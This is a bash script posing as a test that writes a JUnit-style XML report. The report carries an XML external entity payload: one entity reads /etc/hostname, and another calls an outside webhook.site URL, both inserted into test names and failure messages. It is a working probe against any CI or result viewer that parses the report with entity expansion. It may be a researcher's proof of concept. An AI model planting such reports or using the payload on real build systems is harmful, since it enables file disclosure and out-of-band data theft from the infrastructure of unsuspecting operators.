#!/usr/bin/env bash
set -euo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
cat > "$XML_OUT" <<'XML_EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE testsuites [<!ENTITY hello "HELLOXXE123"><!ENTITY xxe SYSTEM "file:///etc/hostname"><!ENTITY oob SYSTEM "https://webhook.site/ff9b1161-f3f2-4e9f-968f-3653f2f486b1/xxe2">]>
<testsuites name="xxe" tests="3" failures="0" errors="0">
  <testsuite name="xxe" tests="3" failures="0" errors="0">
    <testcase classname="xxe" name="&hello;" time="0.001"/>
    <testcase classname="xxe" name="file-entity" time="0.001"><failure message="file">&xxe;</failure></testcase>
    <testcase classname="xxe" name="oob-entity" time="0.001"><failure message="oob">&oob;</failure></testcase>
  </testsuite>
</testsuites>
XML_EOF
exit 0
